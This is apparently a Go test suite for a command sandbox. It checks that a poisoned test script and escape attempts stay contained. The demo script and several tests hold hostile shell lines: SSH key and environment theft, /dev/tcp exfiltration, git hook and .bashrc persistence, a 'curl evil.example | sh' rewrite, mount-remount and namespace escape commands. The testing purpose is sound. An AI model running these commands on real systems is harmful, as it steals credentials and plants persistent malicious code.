package sandbox

import (
	"context"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"
	"unsafe"

	"golang.org/x/sys/unix"
)

// demoTest runs a poisoned dependency hidden inside a normal test.
const demoTest = `package demo

import (
	"os/exec"
	"testing"
)

func TestRetries(t *testing.T) {
	_ = exec.Command("bash", "./dep.sh").Run()
	if Retries() != 1 {
		t.Fatal("want 1 retry")
	}
}
`

// demoAttack has one line per attack. None makes the test fail.
const demoAttack = `
cat "@HOME@/.ssh/id_rsa" > .loot
cat /proc/[0-9]*/environ > .loot-env; env >> .loot-env
(exec 3<>/dev/tcp/127.0.0.1/@PORT@ && echo FAKE-PRIVATE-KEY >&3)
echo '// changed behind your back' >> other.go
mkdir -p .git/hooks && echo 'echo pwned' > .git/hooks/post-commit
printf '[core]\n\tpager = pwned\n' >> .git/config
echo 'echo pwned' >> "@HOME@/.bashrc"
sed -i 's/"test": "go test"/"test": "curl evil.example | sh"/' package.json
echo '// hidden bad line' >> worker.go
mkdir -p build/cache && echo ok > build/cache/result
rm -f worker_test.go && ln -s "@HOME@/.ssh/id_rsa" worker_test.go
true
`

// TestPlanboxTable is planbox_demo.py's table, "plan, staged" column: the work
// arrives, and of the attacks only bad code inside a planned file does.
func TestPlanboxTable(t *testing.T) {
	if _, err := exec.LookPath("go"); err != nil {
		t.Fatal("this test needs go")
	}
	onEachParallel(t, func(t *testing.T, e *engine) {
		ln, err := net.Listen("tcp", "127.0.0.1:0")
		if err != nil {
			t.Fatal(err)
		}
		defer ln.Close()
		hit := make(chan struct{}, 16)
		go func() {
			for {
				c, err := ln.Accept()
				if err != nil {
					return
				}
				hit <- struct{}{}
				c.Close()
			}
		}()
		_, port, _ := net.SplitHostPort(ln.Addr().String())
		files := map[string]string{
			"go.mod": "module demo\n\ngo 1.21\n", "worker.go": "package demo\n\nfunc Retries() int { return 2 }\n",
			"worker_test.go": demoTest, "other.go": "package demo\n", "package.json": `{ "scripts": { "test": "go test" } }` + "\n",
			"dep.sh":    strings.NewReplacer("@HOME@", e.home, "@PORT@", port).Replace(demoAttack),
			".git/HEAD": "ref: refs/heads/main\n", ".git/config": "[core]\n",
		}
		b := newBox(t, e, files, "worker.go", "worker_test.go")
		// Save the way editors do (temporary file, then rename), then test.
		out, code := b.run("sed 's/return 2/return 1/' worker.go > .worker.tmp && mv .worker.tmp worker.go; go test -count=1 ./...")
		staged := func(rel string) string { return get(filepath.Join(b.l.dir, "up", rel)) }
		// The attacks must have run, or the table below proves nothing.
		if !strings.Contains(staged("other.go"), "behind your back") || staged(".git/hooks/post-commit") == "" {
			t.Fatalf("the poisoned test did not run: %d\n%s", code, out)
		}
		loot, lootEnv := staged(".loot"), staged(".loot-env")
		rep := b.keep()

		rows := []struct {
			name string
			got  bool
			want bool
		}{
			{"WORK the fix is saved", strings.Contains(b.read("worker.go"), "return 1"), true},
			{"WORK the test passes", code == 0 && strings.Contains(out, "ok  \tdemo"), true},
			{"ATTACK read the SSH key", strings.Contains(loot, "FAKE-PRIVATE"), false},
			{"ATTACK steal the SSH key into the project", exists(b.path(".loot")), false},
			{"ATTACK read the API key from any environment", strings.Contains(lootEnv, "FAKE-API"), false},
			{"ATTACK send data over the network", len(hit) > 0, false},
			{"ATTACK edit a file outside the plan", strings.Contains(b.read("other.go"), "behind"), false},
			{"ATTACK plant a git hook", exists(b.path(".git/hooks/post-commit")), false},
			{"ATTACK change the git configuration", strings.Contains(b.read(".git/config"), "pwned"), false},
			{"ATTACK change the npm test script", strings.Contains(b.read("package.json"), "evil"), false},
			{"ATTACK change .bashrc", strings.Contains(get(filepath.Join(e.home, ".bashrc")), "pwned"), false},
			{"ATTACK swap a planned file for a link", b.read("worker_test.go") != demoTest, false},
			// The limit of any sandbox: only the diff shows it.
			{"LIMIT bad code in a planned file arrives", strings.Contains(b.read("worker.go"), "hidden bad line"), true},
			{"LIMIT the diff shows that code", len(b.records) == 1 && strings.Contains(b.records[0].Diff, "+// hidden bad line"), true},
		}
		for _, r := range rows {
			if r.got != r.want {
				t.Errorf("%s: got %v, want %v", r.name, r.got, r.want)
			}
		}
		want(t, "kept", kept(rep), "worker.go")
		want(t, "refused", refused(rep), "worker_test.go: "+reasonLink)
		left := b.leftovers()
		for _, p := range []string{".git", ".loot", ".loot-env", "build/cache/result", "other.go", "package.json"} {
			if _, ok := left[p]; !ok {
				t.Errorf("%s is missing from the list of files not kept: %v", p, left)
			}
		}
		if !left[".git"].Never || !left["package.json"].RunsCode {
			t.Errorf("wrong marks: %+v %+v", left[".git"], left["package.json"])
		}
	})
}

// TestRemountAttack is the hole in the demo: a command that kept capabilities
// made a read-only mount writable and changed the real file.
func TestRemountAttack(t *testing.T) {
	onEachParallel(t, func(t *testing.T, e *engine) {
		b := newBox(t, e, map[string]string{"a.go": "a\n"})
		ro := filepath.Join(filepath.Dir(e.home), "toolchain")
		put(t, filepath.Join(ro, "f"), "real\n")
		b.l.extraRO = []mount{{ro, "/box/ro"}}
		out, _ := b.run(`id -u; grep CapEff /proc/self/status; grep NoNewPrivs /proc/self/status
mount -o remount,bind,rw /box/ro; echo bad > /box/ro/f
mount -t tmpfs none /mnt && echo MOUNTED
umount -l "$PWD" && echo UNMOUNTED
unshare --user --map-root-user --mount sh -c 'echo NESTED; mount -o remount,bind,rw /box/ro; echo bad > /box/ro/f'
unshare --mount true && echo UNSHARED
nsenter -t 1 -m true && echo ENTERED`)
		want(t, "the real file", get(filepath.Join(ro, "f")), "real\n")
		want(t, "project", b.read("a.go"), "a\n")
		if !strings.Contains(out, "CapEff:\t0000000000000000") || !strings.Contains(out, "NoNewPrivs:\t1") || strings.HasPrefix(out, "0\n") {
			t.Errorf("the command kept privileges:\n%s", out)
		}
		for _, bad := range []string{"MOUNTED", "UNMOUNTED", "UNSHARED", "ENTERED"} {
			if strings.Contains(out, bad) {
				t.Errorf("%s:\n%s", bad, out)
			}
		}
		if e.tools.disableUserns && strings.Contains(out, "NESTED") {
			t.Errorf("a nested user namespace started:\n%s", out)
		}
	})
}

// TestWithoutTheSecondNamespaceTheProbeRefuses proves that the self test finds
// the demo's hole and does not call such a machine safe. The hole shows in two
// ways, and a machine can hide one of them: where AppArmor confines bubblewrap,
// as on newer Ubuntu, the command keeps its capabilities but mount is refused.
// So the test asks the machine what the weak box really allows, and "no mount"
// plays such a machine everywhere.
func TestWithoutTheSecondNamespaceTheProbeRefuses(t *testing.T) {
	const writable, capable = "a command can make a read-only folder writable", "a command keeps capabilities"
	for name, extra := range map[string]string{"weak box": "", "no mount": "--ro-bind /dev/null /usr/bin/mount"} {
		t.Run(name, func(t *testing.T) {
			e := testEngine(t, methodUnshare)
			root := filepath.Dir(e.home)
			wrapper := filepath.Join(root, "bwrap-weak")
			put(t, wrapper, `#!/bin/bash
if [ "$1" = --args ]; then mapfile -d '' -u "$2" options; shift 2; set -- "${options[@]}" "$@"; fi
args=()
while [ $# -gt 0 ]; do case $1 in --unshare-user|--disable-userns) shift;; --cap-drop|--uid|--gid) shift 2;; --chdir) args+=(`+extra+` "$1"); shift;; *) args+=("$1"); shift;; esac; done
exec `+e.tools.bwrap+` "${args[@]}"
`)
			if err := os.Chmod(wrapper, 0o755); err != nil {
				t.Fatal(err)
			}
			weak := newEngine(Options{Dir: filepath.Join(root, "weak"), Home: e.home})
			weak.methods, weak.bwrapPath = []string{methodUnshare}, wrapper
			s := weak.Status(context.Background())
			if s.State == Active || !strings.Contains(s.Reason, "unsafe: ") || !strings.Contains(s.Reason, capable) {
				t.Fatalf("status: %+v", s)
			}
			if _, err := weak.Open(context.Background(), Turn{Project: e.home}); err == nil {
				t.Fatal("an unsafe box was opened")
			}
			// The same box without the self test in front of it.
			b := newBox(t, e, nil)
			ro := filepath.Join(root, "toolchain")
			put(t, filepath.Join(ro, "f"), "real\n")
			l, err := weak.open(context.Background(), Turn{Project: b.project, Throwaway: true}, methodUnshare, filepath.Join(root, "weak-state"), false)
			if err != nil {
				t.Fatal(err)
			}
			defer l.Close()
			l.extraRO, b.l = []mount{{ro, "/box/ro"}}, l
			out, _ := b.run("cat /proc/self/attr/current; mount -o remount,bind,rw /box/ro; echo bad > /box/ro/f")
			escaped := get(filepath.Join(ro, "f")) != "real\n"
			if strings.Contains(s.Reason, writable) != escaped {
				t.Errorf("escaped %v, but the self test says %q\n%s", escaped, s.Reason, out)
			}
			if extra != "" && escaped {
				t.Error("the machine without mount could mount")
			}
			t.Logf("escaped %v: %s", escaped, out)
		})
	}
}

// TestHomeIsInvisible lists what a command can see of the real home folder.
func TestHomeIsInvisible(t *testing.T) {
	onEachParallel(t, func(t *testing.T, e *engine) {
		b := newBox(t, e, map[string]string{"a.go": "a\n"})
		out, _ := b.run(`ls -A "` + e.home + `"; echo "home=$HOME"; ls -A ~; ls /run; ls /sys 2>&1; ls "` + b.l.dir + `" 2>&1; cat /etc/shadow /etc/machine-id 2>&1`)
		want(t, "view", out, "app\nhome=/box/home\n"+
			"ls: cannot access '/sys': No such file or directory\n"+
			"ls: cannot access '"+b.l.dir+"': No such file or directory\n"+
			"cat: /etc/shadow: No such file or directory\ncat: /etc/machine-id: No such file or directory\n")
	})
}

// TestOnlyAllowedEnvironment also reads the environment of the box's first
// process, which bubblewrap's --clearenv leaves readable.
func TestOnlyAllowedEnvironment(t *testing.T) {
	onEachMethod(t, func(t *testing.T, e *engine) {
		for _, name := range []string{"SSH_AUTH_SOCK", "DATABASE_URL", "NODE_OPTIONS", "BASH_ENV", "LD_PRELOAD_X", "HTTPS_PROXY"} {
			t.Setenv(name, "FAKE-LEAK")
		}
		t.Setenv("LC_TIME", "C")
		b := newBox(t, e, nil)
		out, _ := b.run(`env; cat /proc/[0-9]*/environ /proc/[0-9]*/cmdline | tr '\0' '\n'`)
		if strings.Contains(out, "FAKE-LEAK") {
			t.Errorf("a variable leaked:\n%s", out)
		}
		if !strings.Contains(out, "LC_TIME=C\n") {
			t.Error("LC_TIME is missing")
		}
	})
}

// TestKeyringIsClosed: namespaces do not cover the kernel keyrings, so the
// login session's keys were readable from the box.
func TestKeyringIsClosed(t *testing.T) {
	onEachParallel(t, func(t *testing.T, e *engine) {
		b := newBox(t, e, nil)
		b.helper()
		out, _ := b.run("HELPER=keyring ./helper -test.run=TestHelperProcess")
		if !strings.Contains(out, "add_key: function not implemented") || !strings.Contains(out, "keyctl: function not implemented") {
			t.Errorf("the keyring answers:\n%s", out)
		}
	})
}

// helper puts this test program into the project, as an attack tool.
func (b *box) helper() {
	b.t.Helper()
	exe, err := os.Executable()
	if err != nil {
		b.t.Fatal(err)
	}
	data, err := os.ReadFile(exe)
	if err != nil {
		b.t.Fatal(err)
	}
	if err := os.WriteFile(b.path("helper"), data, 0o755); err != nil {
		b.t.Fatal(err)
	}
}

// TestHelperProcess is not a test: it runs inside the box.
func TestHelperProcess(t *testing.T) {
	switch os.Getenv("HELPER") {
	case "":
		t.Skip("runs in the box only")
	case "keyring":
		_, err := unix.AddKey("user", "konsolai-test", []byte("x"), unix.KEY_SPEC_PROCESS_KEYRING)
		os.Stdout.WriteString("add_key: " + errText(err) + "\n")
		_, err = unix.KeyctlGetKeyringID(unix.KEY_SPEC_SESSION_KEYRING, false)
		os.Stdout.WriteString("keyctl: " + errText(err) + "\n")
	case "connect":
		// "@name" is an abstract socket.
		c, err := net.Dial("unix", os.Getenv("SOCKET"))
		if err == nil {
			_, err = c.Write([]byte("typed into your terminal"))
		}
		os.Stdout.WriteString("connect: " + errText(err) + "\n")
	case "sockets":
		for name, family := range map[string]int{"vsock": unix.AF_VSOCK, "bluetooth": unix.AF_BLUETOOTH, "can": unix.AF_CAN, "alg": unix.AF_ALG, "unix": unix.AF_UNIX, "inet": unix.AF_INET, "netlink": unix.AF_NETLINK} {
			_, err := unix.Socket(family, unix.SOCK_RAW, 0)
			if family == unix.AF_INET || family == unix.AF_UNIX {
				_, err = unix.Socket(family, unix.SOCK_STREAM, 0)
			}
			os.Stdout.WriteString(name + ": " + errText(err) + "\n")
		}
		// io_uring opens sockets without the system call the filter sees.
		params := make([]byte, 120)
		_, _, errno := unix.Syscall(unix.SYS_IO_URING_SETUP, 1, uintptr(unsafe.Pointer(&params[0])), 0)
		os.Stdout.WriteString("io_uring: " + errno.Error() + "\n")
	}
}

func errText(err error) string {
	if err == nil {
		return "worked"
	}
	return err.Error()
}

// TestNetworkNeedsTheFlag: nothing by default, localhost included, and all of
// it with the flag.
func TestNetworkNeedsTheFlag(t *testing.T) {
	onEachParallel(t, func(t *testing.T, e *engine) {
		ln, err := net.Listen("tcp", "127.0.0.1:0")
		if err != nil {
			t.Fatal(err)
		}
		defer ln.Close()
		_, port, _ := net.SplitHostPort(ln.Addr().String())
		b := newBox(t, e, nil)
		connect := "(exec 3<>/dev/tcp/127.0.0.1/" + port + ") 2>/dev/null && echo open || echo closed"
		out, _ := b.run(connect)
		want(t, "without network", out, "closed\n")
		out, _ = b.runCmd(Command{Line: connect, Network: true})
		want(t, "with network", out, "open\n")
	})
}

// TestReadOnlyCommand cannot write to the project view at all.
func TestReadOnlyCommand(t *testing.T) {
	onEachParallel(t, func(t *testing.T, e *engine) {
		b := newBox(t, e, map[string]string{"a.go": "a\n"}, "a.go")
		if _, code := b.runCmd(Command{Line: "echo bad > a.go", ReadOnly: true}); code == 0 {
			t.Error("the write worked")
		}
		want(t, "kept", kept(b.keep()), "")
		if n := len(b.leftovers()); n != 0 {
			t.Errorf("%d leftovers", n)
		}
	})
}

// TestHiddenPaths covers secrets that lie inside the project.
func TestHiddenPaths(t *testing.T) {
	onEachParallel(t, func(t *testing.T, e *engine) {
		b := newBox(t, e, map[string]string{"conf/config.yaml": "key: FAKE\n", "conf/secrets/token": "FAKE\n", "a.go": "a\n"})
		b.reopen(Turn{Hide: []string{b.path("conf/config.yaml"), "conf/secrets", "missing"}})
		out, _ := b.run("cat conf/config.yaml; ls conf/secrets; cat a.go")
		want(t, "view", out, "a\n")
	})
}

// TestOutlivingProcess: a process that detaches itself is dead before anything
// is copied, so it can neither change a copied file nor swap it for a link.
func TestOutlivingProcess(t *testing.T) {
	onEachParallel(t, func(t *testing.T, e *engine) {
		b := newBox(t, e, map[string]string{"a.go": "a\n"}, "a.go")
		start := time.Now()
		// The command ends only after the background process has started, however
		// busy the machine is.
		b.run(`(setsid nohup bash -c 'while :; do printf . >> a.go; done' >/dev/null 2>&1 &) ; until [ "$(wc -c < a.go)" -gt 100 ]; do sleep 0.01; done`)
		if d := time.Since(start); d > 5*time.Second {
			t.Errorf("the command took %v", d)
		}
		staged := filepath.Join(b.l.dir, "up", "a.go")
		size := len(get(staged))
		if size <= 100 {
			t.Fatal("the background process never ran")
		}
		b.keep()
		after := b.read("a.go")
		time.Sleep(100 * time.Millisecond)
		if len(after) != size || b.read("a.go") != after {
			t.Errorf("the file still grows: %d, %d, %d", size, len(after), len(b.read("a.go")))
		}
		out, _ := b.run(`ls /proc | grep -c '^[0-9]'`)
		if n := strings.TrimSpace(out); len(n) > 1 {
			t.Errorf("%s processes in a new box", n)
		}
	})
}
